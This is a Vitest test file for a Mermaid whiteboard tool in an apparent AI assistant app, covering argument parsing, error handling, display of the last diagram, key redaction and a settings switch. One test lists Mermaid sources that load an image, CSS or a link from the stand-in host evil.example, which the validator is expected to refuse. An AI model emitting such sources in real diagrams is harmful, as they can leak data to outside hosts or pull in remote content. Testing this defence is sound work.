import { describe, expect, it } from 'vitest';
import { ToolCallTracker } from '#lib/conversation/tool-calls.ts';
import { assembleSessionConfig, type PromptContext } from '#lib/prompts/assemble.ts';
import { effectiveSettings } from '#lib/projects.ts';
import {
	defaultProject,
	DEFAULT_SETTINGS,
	type JsonValue,
	type ToolCall
} from '#lib/store/index.ts';
import { MermaidSyntaxError, MermaidUnavailableError } from '#lib/whiteboard/mermaid.ts';
import {
	DRAW_MERMAID_DEFINITION,
	drawMermaidTool,
	lastDiagram,
	parseDrawArgs,
	SOURCE_LIMIT,
	whiteboardTools
} from '#lib/tools/draw-mermaid.ts';
import { createRegistry, ToolError } from '#lib/tools/registry.ts';

const FLOW = 'flowchart TD\n  A[Start] --> B[Done]';

const call = (over: Partial<ToolCall>): ToolCall => ({
	conversationId: 'c1',
	callId: 'call_1',
	name: 'draw_mermaid',
	kind: 'function',
	args: { source: FLOW },
	status: 'done',
	label: 'Drew a diagram on the whiteboard',
	startMs: 0,
	...over
});

describe('draw_mermaid arguments', () => {
	it('has a strict schema asking for the source only', () => {
		expect(DRAW_MERMAID_DEFINITION).toMatchObject({
			strict: true,
			parameters: {
				required: ['source'],
				additionalProperties: false,
				properties: { source: { type: 'string' } }
			}
		});
	});

	it('takes the source as text, trimmed', () => {
		expect(parseDrawArgs({ source: `\n  ${FLOW}\n` })).toBe(FLOW);
	});

	it('strips a Markdown fence the model put around the source', () => {
		expect(parseDrawArgs({ source: `\`\`\`mermaid\n${FLOW}\n\`\`\`` })).toBe(FLOW);
		expect(parseDrawArgs({ source: `\`\`\`\n${FLOW}\n\`\`\`\n` })).toBe(FLOW);
	});

	it('refuses sources that could load or link to another site, with the reason for the model', () => {
		const bad = [
			'flowchart TD\n  A@{ img: "https://evil.example/?m=x" } --> B',
			'%%{init: {"themeCSS": "svg{background:url(https://evil.example)}"}}%%\nflowchart TD\n A-->B',
			'flowchart TD\n  A --> B\n  click A "https://evil.example"'
		];
		for (const source of bad) {
			expect(() => parseDrawArgs({ source })).toThrow(ToolError);
			expect(() => parseDrawArgs({ source })).toThrow(/board is unchanged/);
		}
	});

	it('rejects a missing, non-text, empty or huge source', () => {
		for (const args of [{}, null, [], 'flowchart', { source: 3 }, { source: '  ' }]) {
			expect(() => parseDrawArgs(args as JsonValue)).toThrow(ToolError);
		}
		expect(() => parseDrawArgs({ source: 'x'.repeat(SOURCE_LIMIT + 1) })).toThrow(/too big/);
		expect(parseDrawArgs({ source: 'x'.repeat(SOURCE_LIMIT) })).toHaveLength(SOURCE_LIMIT);
	});
});

describe('draw_mermaid tool', () => {
	it('answers ok at once when the source is valid, and passes the cleaned source on', async () => {
		const seen: string[] = [];
		const tool = drawMermaidTool({
			validate: (s) => (seen.push(s), Promise.resolve())
		});
		await expect(tool.run({ source: `\`\`\`mermaid\n${FLOW}\n\`\`\`` })).resolves.toMatchObject({
			ok: true
		});
		expect(seen).toEqual([FLOW]);
	});

	it('hands the parser’s message back to the model on a syntax error', async () => {
		const tool = drawMermaidTool({
			validate: () => Promise.reject(new MermaidSyntaxError('Parse error on line 2: oops'))
		});
		const error = await tool.run({ source: 'flowchart TD\n A[' }).catch((e: unknown) => e);
		expect(error).toBeInstanceOf(ToolError);
		expect((error as Error).message).toContain('Parse error on line 2: oops');
		expect((error as Error).message).toContain('the board is unchanged');
	});

	it('says so when the diagram library could not be loaded', async () => {
		const tool = drawMermaidTool({
			validate: () => Promise.reject(new MermaidUnavailableError('Failed to fetch'))
		});
		await expect(tool.run({ source: FLOW })).rejects.toThrow(/could not load/);
	});

	it('does not validate a bad call', async () => {
		let validated = false;
		const tool = drawMermaidTool({ validate: () => ((validated = true), Promise.resolve()) });
		await expect(tool.run({ source: '' })).rejects.toBeInstanceOf(ToolError);
		expect(validated).toBe(false);
	});

	it('names its activity lines', () => {
		const tool = drawMermaidTool({ validate: () => Promise.resolve() });
		expect(tool.label({ source: FLOW })).toBe('Drawing a diagram…');
		expect(tool.doneLabel?.({ source: FLOW }, { ok: true })).toBe(
			'Drew a diagram on the whiteboard'
		);
	});
});

describe('the board', () => {
	it('shows the last successful call, so a new diagram replaces the old one', () => {
		const calls = [
			call({ callId: 'a', args: { source: 'flowchart TD\n  A --> B' } }),
			call({ callId: 'b', args: { source: 'flowchart TD\n  X --> Y' } })
		];
		expect(lastDiagram(calls)).toEqual({ callId: 'b', source: 'flowchart TD\n  X --> Y' });
	});

	it('keeps the previous diagram when a later call failed or is still being checked', () => {
		const calls = [
			call({ callId: 'a' }),
			call({ callId: 'b', status: 'error', error: 'Parse error', args: { source: 'bad' } }),
			call({ callId: 'c', status: 'running', args: { source: 'flowchart TD\n  P --> Q' } })
		];
		expect(lastDiagram(calls)).toEqual({ callId: 'a', source: FLOW });
	});

	it('is empty without a successful draw and ignores other tools and bad stored data', () => {
		expect(lastDiagram([])).toBeUndefined();
		expect(
			lastDiagram([
				call({ name: 'save_memory' }),
				call({ callId: 'b', status: 'error', args: { source: FLOW } }),
				call({ callId: 'c', args: {} }),
				call({ callId: 'd', args: { source: '   ' } }),
				call({ callId: 'e', args: 'not an object' })
			])
		).toBeUndefined();
	});

	it('redacts keys and tokens in the source before it is shown or drawn', () => {
		const key = 'sk-abcdefghijklmnopqrstuvwxyz123456';
		const token = 'ghp_abcdefghijklmnopqrstuvwxyz1234';
		const shown = lastDiagram([
			call({ args: { source: `flowchart TD\n  A["key ${key}"] --> B["${token}"]` } })
		])?.source;
		expect(shown).toBeDefined();
		expect(shown).not.toContain('abcdefghijklmnopqrstuvwxyz');
		expect(shown).toContain('sk-…3456');
	});

	it('shows the source of a fenced call without its fence', () => {
		expect(
			lastDiagram([call({ args: { source: `\`\`\`mermaid\n${FLOW}\n\`\`\`` } })])?.source
		).toBe(FLOW);
	});
});

describe('draw_mermaid through the tracker', () => {
	function run(validate: (source: string) => Promise<void>) {
		const sent: [string, JsonValue][] = [];
		const tracker = new ToolCallTracker({
			conversationId: 'c1',
			registry: createRegistry([drawMermaidTool({ validate })]),
			sinceStart: () => 0,
			sendResult: (id, out) => (sent.push([id, out]), true),
			save: () => Promise.resolve(),
			onChange: () => {}
		});
		const draw = (callId: string, source: string) => {
			const item = {
				type: 'function_call',
				call_id: callId,
				name: 'draw_mermaid',
				arguments: JSON.stringify({ source })
			};
			tracker.handle({
				eventType: 'response.output_item.done',
				event: { type: 'response.output_item.done', item },
				item
			});
			return tracker.settled();
		};
		return { tracker, sent, draw };
	}

	it('replaces the board on a good call and returns the error on a bad one, keeping the board', async () => {
		const t = run((s) =>
			s.includes('BAD') ? Promise.reject(new MermaidSyntaxError('Parse error')) : Promise.resolve()
		);
		await t.draw('c1', FLOW);
		expect(t.sent[0]).toEqual(['c1', expect.objectContaining({ ok: true })]);
		expect(lastDiagram(t.tracker.list())?.source).toBe(FLOW);

		await t.draw('c2', 'flowchart TD\n  BAD[');
		expect(t.sent[1][0]).toBe('c2');
		expect(JSON.stringify(t.sent[1][1])).toContain('Parse error');
		expect(t.sent[1][1]).toHaveProperty('error');
		expect(lastDiagram(t.tracker.list())).toMatchObject({ callId: 'c1', source: FLOW });

		await t.draw('c3', 'flowchart TD\n  X --> Y');
		expect(lastDiagram(t.tracker.list())).toMatchObject({
			callId: 'c3',
			source: 'flowchart TD\n  X --> Y'
		});
	});
});

describe('the setting', () => {
	const deps = { validate: () => Promise.resolve() };

	it('offers the tool only when the effective setting is on', () => {
		const on = { ...DEFAULT_SETTINGS, whiteboard: true };
		const off = { ...DEFAULT_SETTINGS, whiteboard: false };
		const project = defaultProject();
		expect(whiteboardTools(on, deps).map((t) => t.name)).toEqual(['draw_mermaid']);
		expect(whiteboardTools(off, deps)).toEqual([]);
		// A project override wins over the global switch, both ways.
		expect(
			whiteboardTools(effectiveSettings(off, { ...project, whiteboard: true }), deps)
		).toHaveLength(1);
		expect(whiteboardTools(effectiveSettings(on, { ...project, whiteboard: false }), deps)).toEqual(
			[]
		);
		expect(whiteboardTools(effectiveSettings(on, project), deps)).toHaveLength(1);
	});

	function config(whiteboard: boolean) {
		const settings = { ...DEFAULT_SETTINGS, whiteboard };
		const ctx: PromptContext = {
			settings,
			project: defaultProject(),
			globalMemory: '',
			projectMemory: '',
			tools: createRegistry(whiteboardTools(settings, deps)).specs
		};
		return assembleSessionConfig(ctx);
	}

	it('puts the tool and its prompt lines into the session config when on (snapshot)', () => {
		expect(config(true)).toMatchSnapshot();
	});

	it('leaves the tool and its prompt lines out of the session config when off (snapshot)', () => {
		const off = config(false);
		expect(off).toMatchSnapshot();
		expect(JSON.stringify(off)).not.toMatch(/draw_mermaid|whiteboard|Mermaid/i);
		expect(JSON.stringify(config(true))).toMatch(/draw_mermaid/);
	});
});
